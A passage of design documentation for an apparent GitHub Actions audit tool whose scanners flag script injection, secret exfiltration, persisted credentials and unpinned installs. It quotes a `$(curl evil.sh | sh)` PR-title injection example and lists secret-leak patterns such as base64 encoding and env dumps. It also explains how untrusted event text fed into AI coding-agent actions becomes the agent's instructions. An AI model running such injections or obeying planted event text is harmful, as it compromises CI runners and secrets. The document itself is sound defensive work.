| `permissions: write-all` at top level                    | **Yes** — over-broad token grant (`severity:medium`)                         |
| `permissions: write-all` on a job                        | **Yes** — over-broad token grant (`severity:medium`)                         |
| Scoped top-level block (e.g. `contents: read`)           | No — least privilege already declared                                        |
| Scoped job-level block                                   | No — the job declares its own least privilege                                |
| `permissions: {}` (empty)                                | No — an explicit no-scope grant                                              |

A finding is raised per workflow (top-level `write-all`) or per job (missing
block, job-level `write-all`); a job-level `write-all` takes precedence over the
missing-block check for that job. Each is filed at `severity:medium` via the
shared `fileWorkflowFinding` helper, deduplicated against the existing
known-open ids plus the actionlint, runner, and SHA-pin pre-files. An in-source
`best-practice-ignore:
BP-PERMISSIONS-…` marker on (or immediately above) the
cited line suppresses the finding. A scanner failure is swallowed so it never
aborts the audit.

The scope is **strictly** missing-block + `write-all` — the decidable part of
check #2. It does **not** attempt `id-token: write` scoping (#9) or
`secrets: inherit` (#24): those need "does the job actually need it" judgement
and stay with the LLM. The v7 prompt permissions checks (#2/#9/#24) are
**retained**, and the pre-filed ids in the known-open list stop Claude
double-filing the unambiguous cases.

### Native script-injection pre-filer

The script-injection scanner
([`run_injection_scanner.ts`](../worker/deno/lib/run_injection_scanner.ts))
deterministically flags the **decidable core** of v7 prompt check #22 (script
injection via untrusted `${{ github.* }}` in `run:` steps). It reads the repo's
workflow files via `readWorkflowFiles`
([`workflow_scan_common.ts`](../worker/deno/lib/workflow_scan_common.ts)), walks
each parsed workflow's `jobs.*.steps[]`, and inspects every step's `run:` string
for a `${{ … }}` expression that interpolates an attacker-controllable context
field. No network, no `gh` API. Composite actions (which use `runs.steps`) and
unparseable workflows are skipped.

The danger: a `${{ … }}` expression is expanded **before** the shell runs, so
shell metacharacters in an attacker-controlled value execute as code. A pull
request titled `$(curl evil.sh | sh)` interpolated into
`run: echo "${{ github.event.pull_request.title }}"` achieves remote code
execution on the runner.

The attacker-controllable allow-list and the trusted-field exclusion set are
encoded **verbatim** from v7 check #22 (kept in lockstep with
`prompts/github_actions_audit/`):

| Field class                         | Members                                                                                                                                                                                                                                                                                                                         |
| ----------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| **Attacker-controllable** (flagged) | `github.event.pull_request.title` / `.body` / `.head.ref` / `.head.label`, `github.event.issue.title` / `.body`, `github.event.comment.body`, `github.event.review.body`, `github.event.commits.*.message`, `github.event.workflow_run.head_branch` / `.head_sha`, `github.event.discussion.title` / `.body`, `github.head_ref` |
| **Trusted** (never flagged)         | `github.sha`, `github.run_id`, `github.repository`, `github.workflow`, `github.actor`                                                                                                                                                                                                                                           |

A `run:` step is flagged only when it interpolates an allow-listed field that is
not on the exclusion set. The intermediate `env:`-var fix — passing the value
through a step- or job-level `env:` variable and referencing it as a quoted
shell variable (`"$TITLE"`) — moves the expression out of the `run:` string, so
a fixed step is **not** flagged. A field name that appears as plain shell text
(outside a `${{ … }}` block) is ignored.

A finding is raised **per affected step** at `severity:high` (the direct-RCE
class, per `prompts/github_actions_audit/prompt.md`) via the shared
`fileWorkflowFinding` helper, deduplicated against the existing known-open ids
plus the actionlint, runner, SHA-pin, and permissions pre-files. An in-source
`best-practice-ignore: BP-INJECTION-…` marker on (or immediately above) the
cited line suppresses the finding. A scanner failure is swallowed so it never
aborts the audit.

The scope is **strictly** the literal `${{ github.* }}`-into-`run:` core — the
most false-positive-sensitive of the native checks, so it favours precision
(only the verbatim allow-list) over recall. The broader injection family
(privileged-trigger justification #6, PWN-request #10/#26, cache poisoning #28,
AI-action trust #29) and anything the conservative native list misses stay with
the v7 prompt #22 check, which is **retained**. The pre-filed ids in the
known-open list stop Claude double-filing the unambiguous cases.

#### AI-action prompt-injection sink (GitLost,)

The same `run_injection_scanner.ts` module carries a **second sink** using the
identical attacker-controllable allow-list: an **AI coding-agent action** step
(`anthropics/claude-code-action`, `anthropics/claude-code-base-action`,
`google-gemini/run-gemini-cli`, `github/copilot-cli`, recognised by the shared
[`ai_action_identifiers.ts`](../worker/deno/lib/ai_action_identifiers.ts)) whose
`with:` inputs interpolate an attacker-controllable `${{ github.event.* }}`
field. Every string (and string-list) `with:` value is inspected — agent actions
expose the prompt under differing keys (`prompt`, `direct_prompt`, `args`, …).
This is the GitLost vector the `run:`-only scan cannot see: untrusted event text
becomes the autonomous agent's instructions.

A finding is raised **per affected agent step** at `severity:high` with a
distinct `BP-AI-INJECTION-<workflow-basename>-<job>-<step-index>` id (so a step
that is both a `run:` and an agent step — impossible in practice, but ids stay
unambiguous — never collides). A non-agent action receiving an untrusted field
(e.g. `actions/checkout` with an attacker `ref:`) is **not** flagged here — that
is check #10 territory. Trusted-only and static `with:` inputs are clean, so the
sanctioned "summarise the release for `${{ github.repository }}`" shape is never
false-positived. The judgement-heavy tail (an agent that _implicitly_ reads the
triggering event body, or event text laundered through a step-output hop) stays
with the v11 prompt check #31.

### Native workflow-trigger pre-filer

The workflow-trigger scanner
([`workflow_trigger_scanner.ts`](../worker/deno/lib/workflow_trigger_scanner.ts))
flags **test/lint/scan workflows that still trigger on push to the default
branch** (part of). Making those workflows PR-only stops them re-running
post-merge on the default branch — the duplicate-required-check problem closes —
while publishers keep firing on push. It reads the repo's workflow files via
`readWorkflowFiles`
([`workflow_scan_common.ts`](../worker/deno/lib/workflow_scan_common.ts)),
classifies each via
[`workflow_classifier.ts`](../worker/deno/lib/workflow_classifier.ts) , and
inspects the `on:` block. No network beyond a single best-effort default-branch
lookup (`getRepoDefaultBranch`, served from the worker's cache).

The check is deliberately conservative — it files only when **both** signals are
unambiguous:

| Signal         | Flags when…                                                                                                                                                                              |
| -------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Classification | `category === "test"` with `confidence === "high"` — `deploy` and `ambiguous` workflows are never flagged                                                                                |
| `on:` trigger  | A push reaches the default branch: `on: push` / `on: [push, …]`; `push:` with no branch filter; `push.branches` matching the default; or `push.branches-ignore` that does not exclude it |

A push config filtering **tags only** never fires on a branch push, so it is not
flagged; a `branches:`/`branches-ignore:` filter is matched against the repo's
actual default branch (so a non-`main` default is honoured). When the default
branch cannot be resolved the pre-filer is skipped (no findings).

Each surviving finding is filed at `severity:low` (a CI-hygiene gap, not a
security or correctness bug) via the shared `fileWorkflowFinding` helper,
deduplicated against the existing known-open ids plus all earlier pre-files. The
body describes the fix — drop `push:` to the default branch, keep `pull_request`
/ `schedule` / `workflow_dispatch`. An in-source
`best-practice-ignore: BP-TRIGGER-…` marker on (or immediately above) the cited
`push:`/`on:` line suppresses the finding. A scanner failure is swallowed so it
never aborts the audit.

**The scan itself raises no PR.** The trigger pre-filer only _detects and files_
— the actual YAML edit rides a normal worker PR through the pre-merge gate,
keeping the default branch read-only and avoiding a bulk YAML rewriter (comment
loss, breaking publishers).

### Native checkout-persist-credentials pre-filer

The checkout-persist-credentials scanner
([`checkout_persist_credentials_scanner.ts`](../worker/deno/lib/checkout_persist_credentials_scanner.ts))
flags every **`actions/checkout` step lacking `persist-credentials:
false`** in
a job that gives no static signal of needing the persisted token (gap from). It
is the deterministic native counterpart to the long-documented v3-slot check #23,
which was recorded as covered but never actually implemented in any prompt
version or scanner. By default checkout writes the workflow's `GITHUB_TOKEN`
into `.git/config`, where any later step in the job — a compromised dependency,
an injected script — can read it; a build/test/lint job rarely needs that
credential.

The check favours **precision over recall** — a job is **skipped** (not flagged)
when it shows any static sign of needing the credential:

| Signal                 | Skips when…                                                                                                                                                                  |
| ---------------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `run:` git write/fetch | A step's `run:` invokes `git push`/`fetch`/`pull`/`submodule`/`clone`/`remote`                                                                                               |
| `run:` `semgrep ci`    | A step's `run:` calls `semgrep ci`: on a pull request it runs `git fetch origin` for the head commit, which a private repository refuses without the token (Issue #6292). `semgrep scan` does not fetch and is not a signal |
| Known push action      | A step's `uses:` references a catalogued git-writing action (`stefanzweifel/git-auto-commit-action`, `endbug/add-and-commit`), `ad-m/github-push-action` with `ssh: true`, or `jamesives/github-pages-deploy-action` with `ssh-key: true` |
| `ssh-key` checkout     | The checkout step itself sets `ssh-key` (non-empty) — the key stays in the git config for later SSH pushes/fetches                                                           |
| `submodules:` checkout | The checkout step itself requests `submodules:` (truthy) — private submodule fetch needs the credential                                                                      |

`peter-evans/create-pull-request`, release-please-action,
`peaceiris/actions-gh-pages` and `crazy-max/ghaction-github-pages` are not
signals: each authenticates with its own token (or key) and never reads the
persisted checkout credential, so a job using one is flagged when its checkout
persists credentials. `cycjimmy/semantic-release-action` is not a signal by
itself — a job whose checkout keeps a token-only origin is flagged — but a job
whose checkout sets `ssh-key` is skipped, because semantic-release first tries
`git push` against the origin URL that checkout set to
`git@<host>:<repo>.git` (and persisted `core.sshCommand` for) when given
`ssh-key`, and only falls back to its `GITHUB_TOKEN`/`GH_TOKEN` URL if that dry
run fails. `ad-m/github-push-action` is a signal in SSH mode
(`with: ssh: true`) and `jamesives/github-pages-deploy-action` is a signal in
its `with: ssh-key: true` mode: both then push with the key `actions/checkout`
persisted from its `ssh-key` input. In their other modes they push with their
own `token`/`ssh-key` input and are not signals.

A checkout that already sets `persist-credentials: false` is safe and never
flagged. The nuanced "a push cannot quite be ruled out" cases are left to the
LLM prompt, which can hedge in prose. Every offending step in one workflow file
is collected into a **single** `severity:medium` finding (Issue #2221) — one
issue per file, its body naming each job/step — filed via the shared
`fileWorkflowFinding` helper and deduplicated against the existing known-open
ids plus all earlier pre-files. The body describes the fix — add
`with: { persist-credentials: false }` — and states that, for a false
positive, a human must commit the in-source suppression marker, because the
worker cannot waive a finding. An in-source
`best-practice-ignore: BP-PERSIST-CREDS-…` marker on (or immediately above) a
cited `uses:` line suppresses that step; the file yields no finding once every
offending step is suppressed. A scanner failure is swallowed so it never aborts
the audit.

### Native broad-artefact-upload pre-filer

The broad-artefact-upload scanner
([`artifact_upload_scanner.ts`](../worker/deno/lib/artifact_upload_scanner.ts))
flags every **`actions/upload-artifact` step whose `with.path` is the whole
workspace** (gap from). It is the deterministic native counterpart to v9 prompt
check #30 — the gap the Corgea checklist §9 ("avoid broad artifact uploads such
as `path: .`") identified: v8 only flagged artefacts that contain the GitHub
environment (checks #3 and #27), never a broad-path upload in general. A
`path: .` upload ships the entire checkout — `.git/` (with the persisted
`GITHUB_TOKEN` unless `persist-credentials: false` was set), any `.env`/build
secret, and all source — to an artefact every collaborator (and anyone on a
public repo) can download.

The check favours **precision over recall** — only the unambiguous
whole-workspace tokens are flagged natively:

| Token                     | Flagged                                             |
| ------------------------- | --------------------------------------------------- |
| `.` / `./`                | The current working directory (the whole checkout)  |
| `*` / `**`                | A bare top-level glob capturing the whole cwd       |
| `${{ github.workspace }}` | The workspace root (with or without a trailing `/`) |

A multi-line `path:` block is flagged when **any** line is a whole-workspace
token. A scoped path (`dist/`, `target/release/bin`) is never flagged, and the
judgement-heavy "otherwise unscoped" long tail (a parent directory, a glob
anchored at the workspace root that is not a bare `*`/`**`) is left to the LLM
prompt. Every offending step in one workflow file is collected into a **single**
finding (Issue #2221) — one issue per file, its body naming each job/step —
filed via the shared `fileWorkflowFinding` helper at `severity:low` baseline,
escalated to `severity:medium` when **any** listed job has secrets in scope (a
`${{ secrets.* }}` reference at workflow-level `env`, the job, or a step) **or**
the workflow uses a trigger from the privileged-trigger set — both statically
decidable. An in-source `best-practice-ignore:
BP-ARTIFACT-UPLOAD-…` marker on
(or immediately above) a cited `uses:` line suppresses that step; the file
yields no finding once every offending step is suppressed. A scanner failure is
swallowed so it never aborts the audit.

### Native secret-exfiltration pre-filer

The secret-exfiltration scanner
([`secret_exfiltration_scanner.ts`](../worker/deno/lib/secret_exfiltration_scanner.ts))
is the deterministic native counterpart to prompt check #27 (Issue #5863,
lessons from the HashiCorp CI compromise). GitHub masks only a secret's literal
value, so any transformation of it reaches the log or an artefact intact. It
runs straight after the broad-artefact-upload pre-filer and flags three forms,
all `severity:high`:

| Kind                    | Flagged                                                                                                                                                               |
| ----------------------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `encoded-secret-output` | One command (pipeline) that references a secret (`${{ secrets.X }}`, `toJSON(secrets)`, or an env var bound to a secret at workflow/job/step level) and applies `base64`, `basenc`, `xxd`, `od`, `hexdump`, `rev`, `fold`, `cut -c`; or bash slicing (`${VAR:N}`, `${VAR:N:M}`, `${VAR: -N}`) of an env var bound to a secret. Command words match as whole words (`node` and `code` never hit `od`). `\` continuations and multi-line `run: \|` blocks are handled. |
| `secrets-serialised`    | `toJSON(secrets)` anywhere in a step (`run`, `with`, `env`).                                                                                                          |
| `env-artifact-upload`   | An `actions/upload-artifact` `path` (single or multi-line) including `$GITHUB_ENV` (`${{ env.GITHUB_ENV }}`, `${{ github.env }}`) or a file an **earlier** step of the same job wrote a secret, `toJSON(secrets)`/`toJSON(env)` or an environment dump (`env`, `printenv`, `export -p`, `declare -x`, bare `set`, `Get-ChildItem env:`) into via `>`, `>>` or `tee`. |

One finding per workflow file (`BP-SECRET-EXFIL-<workflow-basename>`), listing
every offending step, filed via the shared `fileWorkflowFinding` helper. An
in-source `best-practice-ignore: BP-SECRET-EXFIL-…` marker on (or immediately
above) a cited line suppresses that step. Every workflow whose YAML cannot be
parsed fails closed: it yields an `unparsed` item rather than being treated as
clean, and its issue says the workflow could not be parsed so check 27 could not
be run, and asks for the YAML to be fixed (it claims no exposure and gives no
rotation advice). A scanner failure is swallowed so it never aborts the audit.

### Native deploy-secret-environment pre-filer

The deploy-secret-environment scanner
([`deploy_secret_environment_scanner.ts`](../worker/deno/lib/deploy_secret_environment_scanner.ts),
Issue #5860) is the deterministic native counterpart to prompt check #42. It
reports two statically decidable shapes, both in **one `severity:high` issue per
workflow file**:

- a **deploy job** (one that publishes or releases — `npm publish`,
  `docker push`, `gh release create`, a release action and so on) that reads a
  non-`GITHUB_TOKEN` secret without an `environment:` whose deployment-branch
  policy allows only the default branch; and
- a workflow that triggers on **`push` with no `branches:` filter** and reads a
  non-`GITHUB_TOKEN` secret anywhere. A `tags:`-only push never runs for a
  branch, so it is not reported.

An Environment limited to the default branch makes GitHub refuse its secrets to
a workflow running on any other branch (the HashiCorp `probe-*` branch attack,
December 2026). The fleet creates `production` this way through
repository-settings hardening. `deploy_environment_policy.ts` holds the
predicates the rule is built from (`customPoliciesOnly`,
`isDefaultBranchPolicy`) and the Environment read (`readEnvironmentPolicy`):
the audit judges with `environmentBranchStatus`, and hardening plans its writes
from the same predicates.
For each deploy job that reads a non-`GITHUB_TOKEN` secret and names a literal
`environment:`, the audit reads that
Environment (`repos/<repo>/environments/<name>` and, when custom policies are
on, its `deployment-branch-policies`). The job is compliant only when the policy
is "selected branches" (custom, not protected branches) and every rule is a
branch rule naming the default branch, at least one. Any Environment name that
passes is accepted, not only `production`. The job is flagged (same finding id)
when it has no `environment:`, uses an `${{ … }}` expression that cannot be
resolved statically, names an Environment that does not exist, or names one
whose policy allows more than the default branch (all branches, protected
branches, other branch patterns or tag rules). When the Environment or the
default branch cannot be read, that job is not judged: the run summary lists a
skipped check `deploy environment '<name>' branch policy` with the reason, and
it is logged, never reported as compliant. The push-without-branches rule is
unchanged. The pre-filer runs after the secret-exfiltration pre-filer and adds
its id to the known-open list so the LLM does not double-file. It shares the
native pre-filer block's `try`/`catch`: a scanner failure never aborts the
audit, but it is **logged at `ERROR`** (`native pre-filer block failed`), named
in the close summary as skipped, and it ends the block, so the pre-filers after
it in that run do not execute.

### Native cloud-credential pre-filer

The cloud-credential scanner
([`cloud_credential_scanner.ts`](../worker/deno/lib/cloud_credential_scanner.ts),
Issue #5862) is the deterministic half of prompt check #11 for cloud providers.
It files **one `severity:medium` issue per workflow file** that hands a job a
stored AWS, Google Cloud or Azure key, all of which GitHub OIDC can replace. It
recognises a key by the secret's name, or by the `env:` or `with:` key the
secret is assigned to, and reports names only.

It stays silent on literal values, step outputs, role ARNs and client ids,
platforms with no OIDC login (Cloudflare, `deno deploy`), and AWS-named keys in
a job that sets a custom endpoint URL (an S3-compatible store). It cannot see
keys stored under an unrecognisable name; the prompt check covers those.

[Cloud deployments with GitHub OIDC](CLOUD-OIDC.md) has the replacement workflow
and the trust condition for each provider.

### Native milestone-branch-filter pre-filer

The milestone-branch-filter scanner
([`milestone_branch_filter_scanner.ts`](../worker/deno/lib/milestone_branch_filter_scanner.ts))
flags every **CI quality workflow whose `pull_request` branch filter misses
milestone feature branches**. Milestone sub-issue PRs target a shared
`milestone/<name>` branch (the planning-delivery workflow, ), so a workflow that
restricts `pull_request.branches` to, say, `[Develop, main]` never runs on those
PRs — they merge into the milestone branch without the gate, and the gap is only
caught later by the single rollup PR into the default branch. It reuses the same
branch-glob matcher as the trigger pre-filer
([`workflow_branch_glob.ts`](../worker/deno/lib/workflow_branch_glob.ts)) and
the shared `readWorkflowFiles` / `classifyWorkflow` plumbing. No network.

The check is deliberately conservative — it files only when **both** signals are
unambiguous:

| Signal                | Flags when…                                                                                                                                                                                                                     |
| --------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Classification        | `category === "test"` with `confidence === "high"` — `deploy` and `ambiguous` workflows are never flagged (a publisher/release workflow should not run on every milestone PR)                                                   |
| `pull_request` filter | A `branches:` list matching no `milestone/<slug>` branch, **or** a `branches-ignore:` list that excludes `milestone/*`. A `pull_request` trigger with **no** branch filter already runs on every PR target and is never flagged |

Coverage is decided by matching each filter against a representative
`milestone/example` branch, so `milestone/*`, `milestone/**`, and `**` all count
as covering. A single-star `branches: ["*"]` does **not** — a GitHub `*` matches
any run of characters _except_ `/`, so it never matches `milestone/<slug>` and
is flagged exactly like `[Develop, main]`. That spelling is the trap: it reads
as "every branch" but silently excludes the dominant merge path (which fixed
this repo's own `gitleaks.yml`, `semgrep.yml` and `markdown-lint.yml`). Each
surviving finding is filed at `severity:medium` (a real gate gap, backstopped by
the final rollup PR) via the shared `fileWorkflowFinding` helper, deduplicated
against the known-open ids plus all earlier pre-files. The body describes the
fix — add `milestone/*` to the `pull_request.branches` filter. An in-source
`best-practice-ignore:
BP-MILESTONE-FILTER-…` marker on (or immediately above)
the cited `pull_request:`/`branches:` line suppresses the finding. A scanner
failure is swallowed so it never aborts the audit.

**The scan itself raises no PR.** Per isolation each repo owns and enforces its
own gate: the pre-filer only _detects and files_, and the YAML edit rides a
normal per-repo worker PR through the pre-merge gate — no shared cross-repo
mechanism.

### Native gitleaks-drift pre-filer

The gitleaks-drift scanner
([`gitleaks_drift_scanner.ts`](../worker/deno/lib/gitleaks_drift_scanner.ts))
flags every **per-repo `gitleaks.yml` copy that has drifted from the canonical
workflow the worker emits today**. The `gitleaks` workflow spec detects presence
by pattern (`["gitleaks/gitleaks-action", "gitleaks"]`), so `auditRepoWorkflows`
counts any file mentioning gitleaks as covered — a copy pushed months ago with
`branches: ["*"]` and `gitleaks-action@v2` scores as fully covered while
scanning almost nothing. Presence is not currency, and each repo keeps its own
committed copy (per-repo isolation), so drift detection is the only thing
keeping those copies honest over time. No network.

| Finding                                | Flags when…                                                                                                                                                                            |
| -------------------------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `BP-GITLEAKS-BRANCH-<basename>`        | The `pull_request.branches` filter matches no `milestone/<slug>` branch — `["*"]` is the common offender, since a GitHub `*` never matches a `/`                                       |
| `BP-GITLEAKS-ACTION-STALE-<basename>`  | `gitleaks/gitleaks-action` is tag-pinned (`@v2`, `@v3`) or pinned to a SHA other than the one `pinnedAction()` resolves today                                                          |
| `BP-GITLEAKS-NO-FALLBACK-<basename>`   | The workflow scans only via the licensed action, with no open-source gitleaks CLI step — Dependabot PRs receive no Actions secrets, so the action exits `ErrLicense` and scans nothing |
| `BP-GITLEAKS-NO-PR-TRIGGER-<basename>` | No gitleaks workflow in the repo declares a `pull_request` trigger at all — the file exists, the PRs are unscanned                                                                     |

The current generated template uses the manifest-pinned, checksum-verified CLI
for both ordinary and Dependabot PRs, with full-range and merged-result scans.
The drift scanner still accepts existing licensed-action workflows that also
carry a CLI fallback; its Action pin and missing-fallback checks preserve that
legacy compatibility. They do not require the new template to use an Action.

A workflow qualifies as a gitleaks workflow only when it genuinely runs gitleaks
— a `uses: gitleaks/gitleaks-action` step or a `run:` step invoking the CLI. A
file that merely names gitleaks in a comment is not one; that conflation is the
defect this pre-filer closes. Composite actions and unparseable YAML yield
nothing and never throw.

The branch finding is **not** double-filed against the milestone-branch-filter
pre-filer above: a real `gitleaks.yml` classifies as `test`/`high`, so that
scanner emits `BP-MILESTONE-FILTER-<basename>` for the same file and the same
gap. The drift scanner runs immediately after it and drops its own branch
finding whenever that id is already open or was filed this run.

Every finding's **Suggested fix** also carries the "Make this scan block merges"
section: refreshing the YAML fixes what gitleaks scans, but the scan still
blocks nothing until its check (`Gitleaks / gitleaks`, derived from the scanned
file's own workflow and job names) is a required status check on the ruleset
gating the **default branch** _and_ the one gating `milestone/**`. A human owns
that change — the worker's token is deliberately denied ruleset permissions.

Each surviving finding is filed at `severity:medium` via the shared
`fileWorkflowFinding` helper, deduplicated against the known-open ids plus all
earlier pre-files. An in-source `best-practice-ignore: BP-GITLEAKS-…` marker on
(or immediately above) the cited line suppresses the finding.

**The scan itself raises no PR.** Per isolation the YAML refresh rides a normal
per-repo worker PR — the pre-filer only detects and files.

### Native gitleaks PR-coverage pre-filer

The PR-coverage scanner
([`gitleaks_pr_coverage_scanner.ts`](../worker/deno/lib/gitleaks_pr_coverage_scanner.ts))
answers the question the file-content audit cannot: did gitleaks actually
**report** on this repo's pull requests? The drift pre-filer above asks whether
the committed copy is current; this one asks whether it ever ran. A present
workflow runs nothing when Actions are disabled for the repository, when the
workflow is disabled in the Actions UI, when its `pull_request` branch filter
misses the PRs' base branch, when a job `if:` never fires, or when a YAML error
stops it being registered — and every one of those reads as "present" to
`auditRepoWorkflows`.

Read-only, via the injected `GhCommandFn`:

1. list the most recently updated closed pull requests
   (`repos/{owner}/{repo}/pulls?state=closed&sort=updated`, 10 by default);
2. read the check runs on each PR's head SHA
   (`repos/{owner}/{repo}/commits/{sha}/check-runs`); and
3. decide whether a gitleaks check reported.

A check run counts as gitleaks when its name mentions gitleaks, or matches a job
that runs gitleaks in one of the repo's own workflows — by job name, by
`<workflow> / <job>`, or by the `<name> (<combination>)` matrix expansion. So
the canonical template's `gitleaks` check matches, and so does a scan living in
a differently-named job of a `quality.yml`. A **`skipped`** conclusion is _not_
a report: a skipped job scans nothing.

| Outcome                                                                          | Result                                                                                                    |
| -------------------------------------------------------------------------------- | --------------------------------------------------------------------------------------------------------- |
| A gitleaks check reported on any sampled PR                                      | No finding — the control is live                                                                          |
| No gitleaks check reported on any sampled PR                                     | One `severity:medium` `BP-GITLEAKS-NOT-OBSERVED` issue naming the sampled PR numbers and the usual causes |
| Only `skipped` conclusions                                                       | Finding, with the skipped PRs named                                                                       |
| The repo has no gitleaks workflow                                                | Nothing — that gap is the missing-workflow issue from `setup/workflow_sync.ts`                            |
| The PR listing failed, there are no closed PRs, or every check-run lookup failed | Nothing filed, and the reason logged — undecidable is never reported as clean                             |

**A partial sample never reads as a clean verdict.** Fewer PRs than requested,
or a check-run lookup that failed for some of them, is stated in the finding's
evidence _and_ logged through the template's logger, so the issue says exactly
what was and was not inspected.

**The scan itself raises no PR.** Per isolation the fix — re-enabling Actions,
re-enabling the workflow, or correcting the branch filter — is a per-repo
change; the pre-filer only detects and files.

### Native unpinned-CI-install pre-filer

The CI-install pin scanner
([`ci_install_pin_scanner.ts`](../worker/deno/lib/ci_install_pin_scanner.ts))
flags every **`run:`-level package install with no exact version pin**, and
every `cargo install` that does not also pass `--locked` or `--frozen` (split
out of). `action_pin_scanner.ts` only inspects `uses:`, so an install inside a
`run:` block was invisible to every native pre-filer: the build resolved
whatever the registry served at that moment, outside any dependency quarantine
(Renovate's `minimumReleaseAge` and Deno's `minimumDependencyAge` cover
manifests only, and a `run:` block is not a manifest). A hijacked release
therefore executes on the runner — with the workflow's `GITHUB_TOKEN` and any
secrets in scope — the instant it is published. Workflows (`jobs.*.steps[].run`)
and composite actions (`runs.steps[].run`) are both scanned. No network.

| Tool    | Flags when…                                                                                                                                                                        | Never flagged                                                                                           |
| ------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------- |
| `npm`   | `npm install` / `npm i` / `npm add <spec>` where `<spec>` carries no exact `name@1.2.3` version (`pkg`, `pkg@3`, `pkg@^14.1.1`)                                                    | `npm ci`, `npm config set …`, and any other non-install subcommand                                      |
| `npx`   | `npx --yes <spec>` / `npx -y <spec>` / `npx -p <spec>` — the **explicit-fetch** forms — with no exact version                                                                      | A bare `npx <spec>`, which prefers the binary already in `node_modules` and is governed by the lockfile |
| `gem`   | `gem install <spec>` with no exact `-v` / `--version`                                                                                                                              | `gem install <spec> -v 1.2.3`                                                                           |
| `cargo` | `cargo install <crate>` with no exact `--version` / `crate@x.y.z`, or with no `--locked` / `--frozen` (`--locked` is accepted anywhere in the command, including before `install`) | `cargo install --locked <crate> --version 1.2.3`                                                        |

Local paths, `file:`, `git+`, `http(s):` specs, shell-variable package specs
(`$TOOL`, `"$TOOL"`), and comment lines are exempt. A shell-variable version
is exempt for cargo only; npm and gem still flag variable versions. Cargo
`--git` / `--path` installs are exempt from version pinning but still require
`--locked` or `--frozen`. An unlocked external-source finding asks only for
locking. For npm, npx, gem and cargo alike, quoted values and GitHub
`${{ … }}` expressions are kept as one token, a backslash outside quotes
escapes the next character, and unquoted shell comments and
redirections (`# …`, `2>&1`, `> /dev/null`) are never read as package
arguments. An expression version, like a shell-variable version, is not
statically decidable: it is exempt for cargo only, while npm and gem flag the
real package once, with the whole expression as its version, and never the
expression's fragments.

**Commands are normalised before matching**. The tool used to
have to be token 0 and the subcommand token 1, so two everyday spellings —
`sudo npm install -g <pkg>` and `npm --global install <pkg>` — read as
clean, and a backslash-continued install produced a garbage finding id.
Normalisation now: joins backslash continuations and quoted strings or GitHub
expressions spanning lines into one command (anchoring the call-site to the
line the command starts on). Heredoc bodies and quoted scripts are
independently normalised, including opening lines, continuations and nested
quotes, without changing the outer quote state. Single-line quoted text is
examined when it contains a command separator or is a shell `-c` or SSH
argument. A double-quoted `-c`/SSH script has one level of double-quote
escaping (`\"`, `\\`, `\$`, `` \` ``) dropped before it is re-scanned, so an
escaped quote inside it does not split into a made-up package name. Heredoc
delimiters undergo shell quote removal; only closed
arithmetic spans suppress heredoc recognition. It splits at
`;`, `|`, `&&`, `||`, background `&` and subshell parentheses outside quotes
and expressions, and strips shell keywords (`then`, `do`, `else`, `elif`, `!`,
`time`, `{`) and wrapper
prefixes (`sudo`, `env`, `command`, `exec`, their flags and flag values,
and leading `VAR=value` assignments), strips cargo toolchain selectors
(`cargo +stable install` is read as `cargo install`), recognises a global
`--locked` wherever it appears in the command (including before `install`),
and locates the subcommand as the first non-flag argument rather than at a
fixed index.

Findings **consolidate one per package coordinate** (`<tool>` + package name),
listing every call-site `file:line`, so a package installed by three workflows
files one issue rather than three (the same anti-flood rule as the SHA-pin
pre-filer). Each is filed at `severity:medium` via the shared
`fileWorkflowFinding` helper, deduplicated against the known-open ids plus all
earlier pre-files. An in-source `best-practice-ignore:
BP-CI-INSTALL-PIN-…`
marker on (or immediately above) the offending line suppresses that call-site. A
scanner failure never aborts the audit, but it is **logged at `ERROR`** rather
than swallowed — the bare `catch {}` it replaces made a broken scanner
indistinguishable from a repo with nothing to find.

**Pin, do not blanket-`--ignore-scripts`.** The suggested fix is an exact
version plus a Renovate `customManagers` regex covering `.github/workflows`,
keeping the pin current inside the quarantine window. Packages whose postinstall
is genuinely required — `pa11y-ci` fetching a browser, for instance — are still
pin-checked, but the finding never pushes the repo towards `--ignore-scripts`,
which would break them.

**The scan itself raises no PR.** Per isolation each repo owns its own
workflows: the pre-filer only _detects and files_, and the pin rides a normal
per-repo worker PR through the pre-merge gate.

### Native dependency-age selection pre-filer

`dependency_age_workflow_scanner.ts` shares shell normalisation and workflow
step collection with the CI-install scanner. It detects literal zero values
(including `PT0H`) for `--minimum-dependency-age` and `--min-dep-age` on native
Deno update commands. It does not infer the runtime values of shell variables
or inspect external scripts. Unreadable YAML produces a not-checked finding.

Findings consolidate per workflow file through the existing author-verified
known-open lookup and `fileWorkflowFinding`; pre-filed ids reach the model's
known-open list. Trusted in-source suppressions apply to the audit. The
file-scoped workflow gate checks the offending steps without those
suppressions. Repository workflow fixes travel through normal reviewed PRs;
the audit adds no shared enforcement workflow.

### Native GHSA advisory pre-filer

The pin scanner proves pin _shape_; this asks the GitHub Advisory Database
whether a pinned action has a disclosed, unpatched vulnerability
(`GHA-SUPPLY-018`). `lib/action_advisory_scanner.ts` enumerates every
third-party `uses:` coordinate across workflow and composite-action files (local
`./` references, first-party `stSoftwareAU/*` and `docker://` images are
exempt), queries `gh api /advisories?ecosystem=actions&affects=<owner/name>`
once per coordinate, and files one finding per advisory as
`BP-GHSA-<owner>-<slug>-<GHSA id>` (severity from the advisory band:
critical/high → `high`, medium → `medium`, else `low`), with the vulnerable
range, first patched version and every call site in the evidence. A lookup that
fails or returns something unparsable is logged loud, named in the close summary
as a skipped check and yields no finding — never a silent "clean".

### Native repository-settings pre-filer

Workflow YAML can be perfect while the repository settings under it are wide
open. `lib/repo_settings_scanner.ts` reads, read-only, the workflow token
defaults (`actions/permissions/workflow`), which actions may run and whether SHA
pinning is enforced (`actions/permissions`), the default branch's pull-request
rule (`rules/branches/<default>` — the approval count; code-owner review is
deliberately off on every fleet repository except VibeCoder, and never a
finding, see THREAT-MODEL R14), secret scanning / push protection
(`security_and_analysis`), and private vulnerability
reporting (`private-vulnerability-reporting`, public repositories only), and the
